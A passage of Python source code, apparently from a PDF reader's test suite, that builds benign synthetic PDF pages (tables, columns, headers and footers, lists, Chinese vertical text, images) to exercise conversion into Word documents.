        review_state,
        long_reply,
        grouped_note,
        dangling_note,
        cross_page_note,
        cycle_a,
        cycle_b,
        deep_root,
        *deep_chain,
    ]
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 14, "Annotation replies sample page 1")],
            annots=page1_annots,
        ),
    )
    doc.set_page(
        1,
        Page(
            lines=[(72, 720, 14, "Annotation replies sample page 2")],
            annots=[page2_note],
        ),
    )
    return doc.build()


def _docx_text_op(font: str, size: float, x: float, y: float, text: str, word_space: float = 0.0) -> str:
    tw = f" {word_space:.2f} Tw" if word_space != 0.0 else ""
    reset_tw = " 0 Tw" if word_space != 0.0 else ""
    return f"BT /{font} {size:g} Tf{tw} {x:g} {y:g} Td {pdf_string(text)} Tj{reset_tw} ET"


_HELVETICA_WIDTHS: dict[str, int] = {
    " ": 278, ",": 278, "-": 333, ".": 278, ":": 278,
    "0": 556, "1": 556, "2": 556, "3": 556, "4": 556,
    "5": 556, "6": 556, "7": 556, "8": 556, "9": 556,
    "A": 667, "B": 667, "C": 722, "D": 722, "E": 667, "F": 611, "G": 778,
    "H": 722, "I": 278, "J": 500, "K": 667, "L": 556, "M": 833, "N": 722,
    "O": 778, "P": 667, "Q": 778, "R": 722, "S": 667, "T": 611, "U": 722,
    "V": 667, "W": 944, "X": 667, "Y": 667, "Z": 611,
    "a": 556, "b": 556, "c": 500, "d": 556, "e": 556, "f": 278, "g": 556,
    "h": 556, "i": 222, "j": 222, "k": 500, "l": 222, "m": 833, "n": 556,
    "o": 556, "p": 556, "q": 556, "r": 333, "s": 500, "t": 278, "u": 556,
    "v": 500, "w": 722, "x": 500, "y": 500, "z": 500,
}


def _justify_word_space(text: str, size: float, target_width_pt: float) -> float:
    base_pt = sum(_HELVETICA_WIDTHS.get(ch, 556) for ch in text) * (size / 1000.0)
    spaces = text.count(" ")
    if spaces == 0:
        return 0.0
    return max(0.0, (target_width_pt - base_pt) / spaces)


def benign_docx_paragraphs() -> bytes:
    """One page exercising alignment (left, center, right, justified), indents, spacing and rules (#877)."""
    doc = Document("docx-paragraphs")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    italic = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Oblique /Encoding /WinAnsiEncoding >>"
    )
    just_line_1 = "Justified body text aligns cleanly along both the left and right margins across lines"
    just_line_2 = "while leaving the concluding line flush left so paragraphs reflow naturally in Word"
    ops: list[str] = [
        # Centered heading + horizontal divider rule below it.
        _docx_text_op("F2", 16, 198, 740, "Annual Compliance Summary"),
        "0.75 w 0.35 0.35 0.35 RG 72 726 m 540 726 l S 0 0 0 RG",
        # Standard left-aligned paragraph.
        _docx_text_op("F1", 11, 72, 704, "This report documents offline verification steps performed prior to release."),
        _docx_text_op("F1", 11, 72, 689, "Every check executes locally without network access or external templates."),
        # First-line indented paragraph (line 1 starts at x=96, body at x=72).
        _docx_text_op(
            "F1",
            11,
            96,
            654,
            "Indented opening paragraphs help readers distinguish formal sections across",
        ),
        _docx_text_op(
            "F1",
            11,
            72,
            639,
            "technical documents. The continuation lines align back to the main left margin",
        ),
        _docx_text_op("F1", 11, 72, 624, "so Word reconstructs a single editable paragraph with a first-line indent."),
        # Left-indented quotation paragraph (all lines at x=108).
        _docx_text_op(
            "F3",
            11,
            108,
            588,
            "Security boundaries remain enforced in the worker regardless of mode.",
        ),
        _docx_text_op(
            "F3",
            11,
            108,
            573,
            "No metadata, timestamps, or PDF font names are written to the package.",
        ),
        # Justified paragraph (first two lines reach x=540 exactly, last line is shorter).
        _docx_text_op(
            "F1",
            11,
            72,
            536,
            just_line_1,
            word_space=_justify_word_space(just_line_1, 11.0, 468.0),
        ),
        _docx_text_op(
            "F1",
            11,
            72,
            521,
            just_line_2,
            word_space=_justify_word_space(just_line_2, 11.0, 468.0),
        ),
        _docx_text_op("F1", 11, 72, 506, "without relying on fixed coordinate text boxes."),
        # Horizontal divider rule below justified paragraph.
        "0.75 w 0.45 0.45 0.45 RG 72 492 m 540 492 l S 0 0 0 RG",
        # Centered caption and right-aligned date.
        _docx_text_op("F3", 10.5, 250, 462, "Centered Caption Line"),
        _docx_text_op("F1", 10.5, 452, 434, "Dated: 2026-12-22"),
    ]
    doc.add_pages([
        Page(
            extra_content=("\n".join(ops) + "\n").encode("latin-1"),
            fonts=f"/F2 {bold} 0 R /F3 {italic} 0 R ",
        )
    ])
    return doc.build()


def benign_docx_bordered_table() -> bytes:
    """Two pages with bordered tables: shaded header, multi-line cell, gridSpan and vMerge (#877)."""
    doc = Document("docx-bordered-table")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    fonts = f"/F2 {bold} 0 R "

    # Page 1: matches POC 09-bordered-table (shaded header, multi-line cell, right-aligned numbers,
    # bottom row merging first 3 columns with gridSpan=3).
    p1: list[str] = [
        _docx_text_op("F2", 16, 72, 740, "Quarterly Expense Summary"),
        _docx_text_op("F1", 11, 72, 714, "The table below has explicit horizontal and vertical grid borders."),
        "0.91 0.93 0.96 rg 72 654 468 26 re f 0 0 0 rg",
        "0.75 w 0.2 0.2 0.2 RG",
    ]
    xs = [72, 240, 350, 430, 540]
    ys = [680, 654, 616, 590, 564, 538]
    for y in ys:
        p1.append(f"{xs[0]} {y} m {xs[4]} {y} l S")
    for idx, x in enumerate(xs):
        y_bottom = ys[4] if idx in (1, 2) else ys[5]
        p1.append(f"{x} {ys[0]} m {x} {y_bottom} l S")
    p1.append("0 0 0 RG")
    p1.extend([
        _docx_text_op("F2", 10.5, 80, 663, "Item"),
        _docx_text_op("F2", 10.5, 248, 663, "Category"),
        _docx_text_op("F2", 10.5, 396, 663, "Qty"),
        _docx_text_op("F2", 10.5, 488, 663, "Amount"),
        _docx_text_op("F1", 10, 80, 639, "Cloud Compute Nodes"),
        _docx_text_op("F1", 10, 80, 625, "(Annual Reserve)"),
        _docx_text_op("F1", 10, 248, 633, "Infrastructure"),
        _docx_text_op("F1", 10, 410, 633, "4"),
        _docx_text_op("F1", 10, 492, 633, "$3,200"),
        _docx_text_op("F1", 10, 80, 599, "Code Signing Cert"),
        _docx_text_op("F1", 10, 248, 599, "Security"),
        _docx_text_op("F1", 10, 410, 599, "1"),
        _docx_text_op("F1", 10, 502, 599, "$450"),
        _docx_text_op("F1", 10, 80, 573, "Hardware Test Rig"),
        _docx_text_op("F1", 10, 248, 573, "QA Lab"),
        _docx_text_op("F1", 10, 410, 573, "2"),
        _docx_text_op("F1", 10, 492, 573, "$1,200"),
        _docx_text_op("F2", 10.5, 80, 547, "Total Approved Budget"),
        _docx_text_op("F2", 10.5, 492, 547, "$4,850"),
        _docx_text_op("F1", 11, 72, 504, "Note: All figures are denominated in USD and audited offline."),
    ])

    # Page 2: bordered table with a vertically merged cell (APAC spanning 2 rows -> vMerge).
    p2: list[str] = [
        _docx_text_op("F2", 16, 72, 740, "Regional Support Roster"),
        _docx_text_op("F1", 11, 72, 714, "The first column merges two APAC rows vertically."),
        "0.93 0.95 0.92 rg 72 654 468 26 re f 0 0 0 rg",
        "0.75 w 0.25 0.25 0.25 RG",
    ]
    xs2 = [72, 180, 360, 540]
    ys2 = [680, 654, 628, 602, 576]
    # Horizontal lines: ys2[2] skips column 0 (x=72..180) so rows 1-2 merge vertically.
    for idx, y in enumerate(ys2):
        x_start = xs2[1] if idx == 2 else xs2[0]
        p2.append(f"{x_start} {y} m {xs2[3]} {y} l S")
    for x in xs2:
        p2.append(f"{x} {ys2[0]} m {x} {ys2[4]} l S")
    p2.append("0 0 0 RG")
    p2.extend([
        _docx_text_op("F2", 10.5, 80, 663, "Region"),
        _docx_text_op("F2", 10.5, 188, 663, "Site"),
        _docx_text_op("F2", 10.5, 368, 663, "Lead"),
        _docx_text_op("F2", 10, 80, 624, "APAC"),
        _docx_text_op("F1", 10, 188, 637, "Taipei"),
        _docx_text_op("F1", 10, 368, 637, "Lin"),
        _docx_text_op("F1", 10, 188, 611, "Tokyo"),
        _docx_text_op("F1", 10, 368, 611, "Sato"),
        _docx_text_op("F2", 10, 80, 585, "EMEA"),
        _docx_text_op("F1", 10, 188, 585, "Frankfurt"),
        _docx_text_op("F1", 10, 368, 585, "Weber"),
    ])

    doc.add_pages([
        Page(extra_content=("\n".join(p1) + "\n").encode("latin-1"), fonts=fonts),
        Page(extra_content=("\n".join(p2) + "\n").encode("latin-1"), fonts=fonts),
    ])
    return doc.build()


def benign_docx_borderless_table() -> bytes:
    """One page with a column-aligned borderless table (matching POC 10-borderless-table, #877)."""
    doc = Document("docx-borderless-table")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    ops: list[str] = [
        _docx_text_op("F2", 16, 72, 740, "Server Inventory (No Borders)"),
        _docx_text_op(
            "F1",
            11,
            72,
            714,
            "The grid below relies solely on column alignment without any drawn border lines.",
        ),
    ]
    cols = [72, 200, 330, 450]
    rows = [
        ("F2", ["Hostname", "Region", "Status", "CPU"]),
        ("F1", ["worker-01", "ap-east-1", "Healthy", "34%"]),
        ("F1", ["worker-02", "ap-east-1", "Healthy", "41%"]),
        ("F1", ["archive-01", "us-west-2", "Standby", "12%"]),
        ("F1", ["verifier-01", "eu-central-1", "Healthy", "28%"]),
    ]
    for r_idx, (font, cells) in enumerate(rows):
        y = 674 - r_idx * 22
        for c_idx, text in enumerate(cells):
            ops.append(_docx_text_op(font, 10.5, cols[c_idx], y, text))
    ops.append(_docx_text_op("F1", 11, 72, 544, "End of borderless table sample."))
    doc.add_pages([
        Page(
            extra_content=("\n".join(ops) + "\n").encode("latin-1"),
            fonts=f"/F2 {bold} 0 R ",
        )
    ])
    return doc.build()


def benign_docx_two_column() -> bytes:
    """One page two-column article with full-width title, abstract, divider rules and conclusion (#878)."""
    doc = Document("docx-two-column")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    italic = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Oblique /Encoding /WinAnsiEncoding >>"
    )
    ops: list[str] = [
        _docx_text_op("F2", 18, 156, 740, "Two-Column Layout Evaluation Report"),
        _docx_text_op(
            "F3",
            11,
            72,
            712,
            "Abstract: This synthetic article places a full-width header above two independent text columns.",
        ),
        "0.5 w 0.4 0.4 0.4 RG 72 698 m 540 698 l S 0 0 0 RG",
        _docx_text_op("F2", 13, 72, 672, "1. Left Column Introduction"),
    ]
    left_p1 = [
        "PDF files store glyphs at explicit page",
        "coordinates without semantic columns.",
        "When exported linearly, left and right",
        "columns often interleave line by line",
        "unless horizontal gaps are segmented.",
    ]
    for i, line in enumerate(left_p1):
        ops.append(_docx_text_op("F1", 10.5, 72, 650 - i * 14, line))
    ops.append(_docx_text_op("F2", 11, 72, 560, "1.1 Reading Order"))
    left_p2 = [
        "Each paragraph inside the left column",
        "must finish completely before the first",
        "line of the right column starts in Word.",
        "Continuous section breaks keep edit flow.",
    ]
    for i, line in enumerate(left_p2):
        ops.append(_docx_text_op("F1", 10.5, 72, 540 - i * 14, line))

    ops.append(_docx_text_op("F2", 13, 324, 672, "2. Right Column Analysis"))
    right_p1 = [
        "Word represents multi-column layouts via",
        "sectPr cols elements so editors can type",
        "naturally and reflow across the gutter.",
        "Gutter spacing should mirror the PDF",
        "column separation of thirty-six points.",
    ]
    for i, line in enumerate(right_p1):
        ops.append(_docx_text_op("F1", 10.5, 324, 650 - i * 14, line))
    ops.append(_docx_text_op("F2", 11, 324, 560, "2.1 Mixed Width Sections"))
    right_p2 = [
        "A concluding full-width paragraph below",
        "both columns verifies whether mixed",
        "one-column and two-column bands can",
        "coexist cleanly on a single page.",
    ]
    for i, line in enumerate(right_p2):
        ops.append(_docx_text_op("F1", 10.5, 324, 540 - i * 14, line))

    ops.extend([
        "0.5 w 0.4 0.4 0.4 RG 72 468 m 540 468 l S 0 0 0 RG",
        _docx_text_op(
            "F1",
            10.5,
            72,
            446,
            "Conclusion: This closing paragraph spans the full page width beneath the two-column region.",
        ),
    ])
    doc.add_pages([
        Page(
            extra_content=("\n".join(ops) + "\n").encode("latin-1"),
            fonts=f"/F2 {bold} 0 R /F3 {italic} 0 R ",
        )
    ])
    return doc.build()


def benign_docx_header_footer() -> bytes:
    """Three pages with repeating running header, footer, divider rules and 'Page N of 3' (#878)."""
    doc = Document("docx-header-footer")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    fonts = f"/F2 {bold} 0 R "
    bodies = [
        (
            "Section 1: Architecture Overview",
            "This first page introduces the isolated worker model and sets",
            "the repeating running header and footer across every page.",
        ),
        (
            "Section 2: IPC Serialization",
            "The second page verifies whether identical top and bottom bands",
            "are recognized as Word page headers and footers with page numbers.",
        ),
        (
            "Section 3: Verification Summary",
            "The final page confirms consistent margins and automatic",
            "page numbering across all three sections of the document.",
        ),
    ]
    pages: list[Page] = []
    for idx, (heading, line1, line2) in enumerate(bodies):
        page_num = idx + 1
        ops = [
            "0.4 0.4 0.4 rg",
            _docx_text_op("F1", 9, 72, 758, "Technical Specification Draft"),
            _docx_text_op("F1", 9, 460, 758, "Doc ID: SPEC-2026"),
            "0.5 w 0.6 0.6 0.6 RG 72 748 m 540 748 l S 0 0 0 RG 0 0 0 rg",
            _docx_text_op("F2", 15, 72, 700, heading),
            _docx_text_op("F1", 11.5, 72, 668, line1),
            _docx_text_op("F1", 11.5, 72, 650, line2),
            _docx_text_op("F1", 11.5, 72, 622, f"Unique body paragraph marker for page {page_num}."),
            "0.5 w 0.6 0.6 0.6 RG 72 56 m 540 56 l S 0 0 0 RG 0.4 0.4 0.4 rg",
            _docx_text_op("F1", 9, 72, 42, "Privacy-first PDF Reader"),
            _docx_text_op("F1", 9, 488, 42, f"Page {page_num} of 3"),
            "0 0 0 rg",
        ]
        pages.append(Page(extra_content=("\n".join(ops) + "\n").encode("latin-1"), fonts=fonts))
    doc.add_pages(pages)
    return doc.build()


def benign_docx_header_footer_zh() -> bytes:
    """Five pages with Chinese repeating header and '第 N 頁，共 5 頁' footer for full/partial tests (#878)."""
    doc = Document("docx-header-footer-zh")
    header_text = "隱私優先技術規格草案"
    page_texts = [
        (f"第 {n} 章節正文內容說明", f"第 {n} 頁，共 5 頁")
        for n in range(1, 6)
    ]
    all_text = header_text + "".join(b + f for b, f in page_texts)
    codes = sorted({ord(ch) for ch in all_text})
    bfchars = "\n".join(f"<{c:04X}> <{c:04X}>" for c in codes)
    to_unicode = (
        "/CIDInit /ProcSet findresource begin\n12 dict begin\nbegincmap\n"
        "/CIDSystemInfo << /Registry (Adobe) /Ordering (UCS) /Supplement 0 >> def\n"
        "/CMapName /Adobe-Identity-UCS def\n/CMapType 2 def\n"
        "1 begincodespacerange\n<0000> <FFFF>\nendcodespacerange\n"
        f"{len(codes)} beginbfchar\n{bfchars}\nendbfchar\n"
        "endcmap\nCMapName currentdict /CMap defineresource pop\nend\nend\n"
    ).encode("latin-1")
    cmap = doc.pdf.add_stream("", to_unicode)
    descriptor = doc.pdf.add(
        "<< /Type /FontDescriptor /FontName /MingLiU /Flags 6 /FontBBox [0 -200 1000 900]"
        " /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 880 /StemV 93 >>"
    )
    cid_font = doc.pdf.add(
        "<< /Type /Font /Subtype /CIDFontType0 /BaseFont /MingLiU"
        " /CIDSystemInfo << /Registry (Adobe) /Ordering (CNS1) /Supplement 0 >>"
        f" /FontDescriptor {descriptor} 0 R >>"
    )
    cjk_font = doc.pdf.add(
        "<< /Type /Font /Subtype /Type0 /BaseFont /MingLiU /Encoding /UniCNS-UCS2-H"
        f" /DescendantFonts [{cid_font} 0 R] /ToUnicode {cmap} 0 R >>"
    )
    fonts = f"/F2 {cjk_font} 0 R "
    hdr_hex = header_text.encode("utf-16-be").hex().upper()
    pages: list[Page] = []
    for body_text, footer_text in page_texts:
        body_hex = body_text.encode("utf-16-be").hex().upper()
        ftr_hex = footer_text.encode("utf-16-be").hex().upper()
        ops = (
            f"BT /F2 9 Tf 72 758 Td <{hdr_hex}> Tj ET\n"
            f"BT /F2 12 Tf 72 680 Td <{body_hex}> Tj ET\n"
            f"BT /F2 9 Tf 260 42 Td <{ftr_hex}> Tj ET\n"
        )
        pages.append(Page(extra_content=ops.encode("latin-1"), fonts=fonts))
    doc.add_pages(pages)
    return doc.build()


def benign_docx_mixed_orientation() -> bytes:
    """Four pages mixing A4 portrait, Letter portrait (with headers/footers), A3 landscape and rotated landscape (without) (#878)."""
    doc = Document("docx-mixed-orientation")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    fonts = f"/F2 {bold} 0 R "

    p1 = "\n".join([
        _docx_text_op("F1", 9, 72, 808, "Quarterly Architecture Review"),
        _docx_text_op("F2", 15, 72, 740, "Page 1: A4 Portrait"),
        _docx_text_op("F1", 11, 72, 710, "A4 portrait body text with running header and dashed page number."),
        _docx_text_op("F1", 9, 286, 42, "- 1 -"),
    ]) + "\n"
    p2 = "\n".join([
        _docx_text_op("F1", 9, 72, 758, "Quarterly Architecture Review"),
        _docx_text_op("F2", 15, 72, 690, "Page 2: US Letter Portrait"),
        _docx_text_op("F1", 11, 72, 660, "US Letter portrait body text continuing the running header."),
        _docx_text_op("F1", 9, 294, 42, "- 2 -"),
    ]) + "\n"
    p3 = "\n".join([
        _docx_text_op("F2", 16, 72, 760, "Page 3: A3 Landscape Diagram"),
        _docx_text_op("F1", 11, 72, 728, "This wide landscape section has no header or footer and must not inherit from page 2."),
    ]) + "\n"
    p4 = "\n".join([
        _docx_text_op("F2", 15, 72, 700, "Page 4: Rotated Landscape Appendix"),
        _docx_text_op("F1", 11, 72, 668, "Rotated 90 degrees so the exported Word section is landscape without headers."),
    ]) + "\n"

    doc.add_pages([
        Page(size=A4, extra_content=p1.encode("latin-1"), fonts=fonts),
        Page(size=LETTER, extra_content=p2.encode("latin-1"), fonts=fonts),
        Page(size=A3_LANDSCAPE, extra_content=p3.encode("latin-1"), fonts=fonts),
        Page(size=LETTER, extra_content=p4.encode("latin-1"), fonts=fonts, extra=" /Rotate 90"),
    ])
    return doc.build()


def benign_docx_varying_header_numbers() -> bytes:
    """Anti-example: three pages whose top/bottom lines carry per-page invoice numbers, dates and chapters (#878)."""
    doc = Document("docx-varying-header-numbers")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    fonts = f"/F2 {bold} 0 R "
    entries = [
        ("Invoice 1001", "Date: 2026-12-01", "Billing details for account Alpha.", "Chapter 1"),
        ("Invoice 1002", "Date: 2026-12-02", "Billing details for account Beta.", "Chapter 2"),
        ("Invoice 1003", "Date: 2026-12-03", "Billing details for account Gamma.", "Chapter 3"),
    ]
    pages: list[Page] = []
    for inv, date_s, body_s, chap_s in entries:
        ops = "\n".join([
            _docx_text_op("F1", 9, 72, 758, inv),
            _docx_text_op("F1", 9, 440, 758, date_s),
            _docx_text_op("F2", 14, 72, 690, body_s),
            _docx_text_op("F1", 9, 72, 42, chap_s),
        ]) + "\n"
        pages.append(Page(extra_content=ops.encode("latin-1"), fonts=fonts))
    doc.add_pages(pages)
    return doc.build()


def benign_docx_distinct_headers() -> bytes:
    """Anti-example: three pages with completely different top and bottom text on every page (#878)."""
    doc = Document("docx-distinct-headers")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    fonts = f"/F2 {bold} 0 R "
    entries = [
        ("Department A - Operations", "Operations summary on page one.", "Confidential Draft A"),
        ("Department B - Engineering", "Engineering summary on page two.", "Internal Review B"),
        ("Department C - Compliance", "Compliance summary on page three.", "Archive Copy C"),
    ]
    pages: list[Page] = []
    for hdr, body_s, ftr in entries:
        ops = "\n".join([
            _docx_text_op("F1", 9, 72, 758, hdr),
            _docx_text_op("F2", 14, 72, 690, body_s),
            _docx_text_op("F1", 9, 72, 42, ftr),
        ]) + "\n"
        pages.append(Page(extra_content=ops.encode("latin-1"), fonts=fonts))
    doc.add_pages(pages)
    return doc.build()


def benign_docx_list() -> bytes:
    """One page with a bulleted list whose items wrap, and a numbered list (#879)."""
    doc = Document("docx-list")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    italic = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Oblique /Encoding /WinAnsiEncoding >>"
    )
    ops: list[str] = [
        _docx_text_op("F2", 16, 72, 740, "Release Readiness Checklist"),
        _docx_text_op("F1", 11, 72, 712, "Verify the following items before publishing:"),
    ]
    # The bullet (0x95 in WinAnsiEncoding) hangs at x=88, the text starts at x=104.
    bullets = [
        (682, "Confirm pdf_worker runs inside AppContainer with zero network access",
         "and no arbitrary filesystem paths."),
        (644, "Ensure DOCX packages strip names, creation timestamps, and generator",
         "metadata to uphold privacy guarantees."),
        (606, "Validate multi-column and table formatting in Microsoft Word.", ""),
    ]
    for y, line1, line2 in bullets:
        ops.append(_docx_text_op("F1", 11, 88, y, "\x95"))
        ops.append(_docx_text_op("F1", 11, 104, y, line1))
        if line2:
            ops.append(_docx_text_op("F1", 11, 104, y - 15, line2))
    ops.append(_docx_text_op("F2", 12, 72, 566, "Numbered Steps"))
    steps = [
        "Open the target PDF document in the viewer.",
        "Select pages and choose Word Document (.docx) export.",
        "Inspect the resulting file in Microsoft Word.",
    ]
    for i, text in enumerate(steps):
        ops.append(_docx_text_op("F1", 11, 88, 542 - i * 20, f"{i + 1}."))
        ops.append(_docx_text_op("F1", 11, 108, 542 - i * 20, text))
    ops += [
        _docx_text_op("F3", 10.5, 250, 456, "Centered Caption Line"),
        _docx_text_op("F1", 10.5, 452, 430, "Dated: 2026-12-25"),
    ]
    doc.add_pages([Page(
        extra_content=("\n".join(ops) + "\n").encode("latin-1"),
        fonts=f"/F2 {bold} 0 R /F3 {italic} 0 R ",
    )])
    return doc.build()


def benign_docx_not_a_list() -> bytes:
    """Anti-example: lines that open like an item of a list and are none (#879)."""
    doc = Document("docx-not-a-list")
    lines = [
        # Years.
        (720, "2026. The year the first release was made."),
        (700, "2027. The year the second one is planned for."),
        # Decimal numbers.
        (660, "3.5 times the usual load was measured in the second run."),
        (640, "4.5 times the usual load was measured in the third run."),
        # Running text that happens to wrap before a number.
        (600, "The committee kept the wording of the first paragraph and struck out section"),
        (586, "1. The rest of the text stays as it was, and so does this sentence."),
        # One dash.
        (546, "- a dash that opens a single line"),
        # Numbers that do not go on from one another.
        (506, "1. The first point on the agenda"),
        (486, "3. The third point on the agenda"),
        (466, "7. The seventh point on the agenda"),
    ]
    ops = "\n".join(_docx_text_op("F1", 11, 72, y, text) for y, text in lines) + "\n"
    doc.add_pages([Page(extra_content=ops.encode("latin-1"))])
    return doc.build()


def benign_docx_picture_beside_text() -> bytes:
    """One page with a picture on the left, a paragraph beside it and one below both (#879)."""
    doc = Document("docx-picture-beside-text")
    bold = doc.pdf.add(
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )

    def pixel(x: int, y: int) -> tuple[int, int, int]:
        return (52, 101, 164) if (x // 16 + y // 16) % 2 == 0 else (237, 212, 0)

    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 64 /Height 64"
        " /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode",
        dc_only_jpeg(64, 64, pixel),
    )
    beside = [
        "This paragraph sits directly to the right of",
        "the 144x144 pt figure. Keeping the image next",
        "to its companion text requires either a",
        "floating anchor (wp:anchor with square wrap)",
        "or a two-column layout band / borderless",
        "table row instead of sequential inline blocks.",
    ]
    ops: list[str] = [
        _docx_text_op("F2", 16, 72, 740, "Figure Beside Paragraph Layout"),
        "q 144 0 0 144 72 560 cm /Im1 Do Q",
    ]
    ops += [_docx_text_op("F1", 11, 236, 690 - i * 18, line) for i, line in enumerate(beside)]
    ops.append(_docx_text_op(
        "F1", 11, 72, 516,
        "Below the figure-and-text row, body content resumes across the full width of the page.",
    ))
    doc.add_pages([Page(
        extra_content=("\n".join(ops) + "\n").encode("latin-1"),
        fonts=f"/F2 {bold} 0 R ",
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def _chinese_fonts(doc: Document, text: str) -> tuple[int, int]:
    """MingLiU, not embedded, for the letters of `text`: written horizontally and vertically."""
    codes = sorted({ord(ch) for ch in text})
    bfchars = "\n".join(f"<{c:04X}> <{c:04X}>" for c in codes)
    to_unicode = (
        "/CIDInit /ProcSet findresource begin\n12 dict begin\nbegincmap\n"
        "/CIDSystemInfo << /Registry (Adobe) /Ordering (UCS) /Supplement 0 >> def\n"
        "/CMapName /Adobe-Identity-UCS def\n/CMapType 2 def\n"
        "1 begincodespacerange\n<0000> <FFFF>\nendcodespacerange\n"
        f"{len(codes)} beginbfchar\n{bfchars}\nendbfchar\n"
        "endcmap\nCMapName currentdict /CMap defineresource pop\nend\nend\n"
    ).encode("latin-1")
    cmap = doc.pdf.add_stream("", to_unicode)
    descriptor = doc.pdf.add(
        "<< /Type /FontDescriptor /FontName /MingLiU /Flags 6 /FontBBox [0 -200 1000 900]"
        " /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 880 /StemV 93 >>"
    )
    cid_font = doc.pdf.add(
        "<< /Type /Font /Subtype /CIDFontType0 /BaseFont /MingLiU"
        " /CIDSystemInfo << /Registry (Adobe) /Ordering (CNS1) /Supplement 0 >>"
        f" /FontDescriptor {descriptor} 0 R /DW2 [880 -1000] >>"
    )
    horizontal, vertical = (
        doc.pdf.add(
            f"<< /Type /Font /Subtype /Type0 /BaseFont /MingLiU /Encoding /UniCNS-UCS2-{way}"
            f" /DescendantFonts [{cid_font} 0 R] /ToUnicode {cmap} 0 R >>"
        )
        for way in "HV"
    )
    return horizontal, vertical


def _chinese_text_op(font: str, size: int, x: int, y: int, text: str) -> str:
    return f"BT /{font} {size} Tf {x} {y} Td <{text.encode('utf-16-be').hex().upper()}> Tj ET"


def benign_docx_vertical_zh() -> bytes:
    """One page with a horizontal Chinese title and two columns of vertical writing (#879)."""
    doc = Document("docx-vertical-zh")
    title = "中文直書一頁"
    columns = [(480, "直書中文排版測試"), (430, "從右到左直行閱讀")]
    horizontal, vertical = _chinese_fonts(doc, title + "".join(text for _, text in columns))
    ops = [_chinese_text_op("F2", 18, 72, 730, title)]
    ops += [_chinese_text_op("F3", 18, x, 680, text) for x, text in columns]
    doc.add_pages([Page(
        extra_content=("\n".join(ops) + "\n").encode("latin-1"),
        fonts=f"/F2 {horizontal} 0 R /F3 {vertical} 0 R ",
    )])
    return doc.build()


def benign_docx_vertical_pages_zh() -> bytes:
    """Four pages of vertical writing: a letter over two pages, two rows, beside a picture (#949)."""
    doc = Document("docx-vertical-pages-zh")
    # Written for this sample.
    sentence = (
        "直書的文件由上往下寫，寫滿一行以後，從左邊的下一行繼續。"
        "匯出成可以編輯的檔案時，每一行的位置、行距與段落開頭的空格都要和原來的頁面一樣，"
        "加進新的字以後，後面的字會自己往左邊移。"
    )
    opening, signature, date = "各位讀者：", "測試語料庫　敬上", "二〇二六年十二月"
    rows_title, picture_title = "上下兩排的直書", "圖片旁邊的直書"
    numbers = [f"第 {number} 頁" for number in range(1, 5)]
    fonts = _chinese_fonts(
        doc, "".join([sentence, opening, signature, date, rows_title, picture_title, *numbers])
    )

    def paragraph(size: int, pitch: int, x: int, y: int, per_line: int, text: str,
                  indent: int = 2) -> tuple[list[str], int]:
        """Lines of `per_line` letters from `x` to the left, and where the next line would be."""
        ops = []
        while text:
            count = per_line - indent
            ops.append(_chinese_text_op("F3", size, x, y - indent * size, text[:count]))
            text, x, indent = text[count:], x - pitch, 0
        return ops, x

    pages = []
    first, x = paragraph(14, 26, 520, 710, 42, opening, 0)
    for times in (3, 2, 1):
        ops, x = paragraph(14, 26, x, 710, 42, sentence * times)
        first += ops
    pages.append(first)

    second, x = paragraph(14, 26, 520, 710, 42, sentence * 2)
    second += paragraph(14, 26, x - 26, 710, 42, signature, 24)[0]
    second += paragraph(14, 26, x - 52, 710, 42, date, 24)[0]
    pages.append(second)

    rows = [_chinese_text_op("F2", 18, 72, 730, rows_title)]
    for y in (690, 390):
        rows += paragraph(12, 20, 530, y, 22, sentence * 2)[0]
    pages.append(rows)

    beside = [
        _chinese_text_op("F2", 18, 72, 730, picture_title),
        "q 180 0 0 140 72 430 cm /Im1 Do Q",
    ]
    beside += paragraph(12, 20, 530, 690, 38, sentence * 3)[0]
    pages.append(beside)

    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 18 /Height 14 "
        "/ColorSpace /DeviceRGB /BitsPerComponent 8 ",
        bytes(
            channel
            for row in range(14)
            for column in range(18)
            for channel in ((60, 110, 180) if (row // 2 + column // 2) % 2 else (225, 235, 245))
        ),
    )
    doc.add_pages([
        Page(
            extra_content=(
                "\n".join([*ops, _chinese_text_op("F2", 10, 290, 30, number)]) + "\n"
            ).encode("latin-1"),
            fonts=f"/F2 {fonts[0]} 0 R /F3 {fonts[1]} 0 R ",
            resources=f"/XObject << /Im1 {image} 0 R >> ",
        )
        for ops, number in zip(pages, numbers)
    ])
    return doc.build()


@dataclass
class Sample:
    path: str
    build: object
    purpose: str
    expected: str
